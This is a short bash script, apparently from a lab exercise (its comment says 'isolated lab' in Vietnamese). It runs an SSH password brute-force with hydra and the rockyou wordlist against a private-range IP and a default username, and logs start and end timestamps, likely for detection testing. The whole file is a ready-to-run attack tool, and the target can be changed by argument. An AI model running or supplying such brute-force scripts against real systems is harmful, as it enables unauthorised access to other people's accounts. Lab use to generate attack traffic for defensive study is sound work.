#!/bin/bash
# S2 — SSH brute-force (ATTACKER, lab cach ly).
set -e
VICTIM="${1:-192.168.207.199}"
USER="${2:-demo_target}"
WORDLIST="${3:-/usr/share/wordlists/rockyou.txt}"
echo "=== S2 SSH brute-force -> $VICTIM:22 user=$USER ==="
echo "START $(date '+%Y-%m-%d %H:%M:%S %z') epoch=$(date +%s)"
hydra -l "$USER" -P "$WORDLIST" -t 4 -V -f ssh://"$VICTIM" || true
echo "END   $(date '+%Y-%m-%d %H:%M:%S %z') epoch=$(date +%s)"
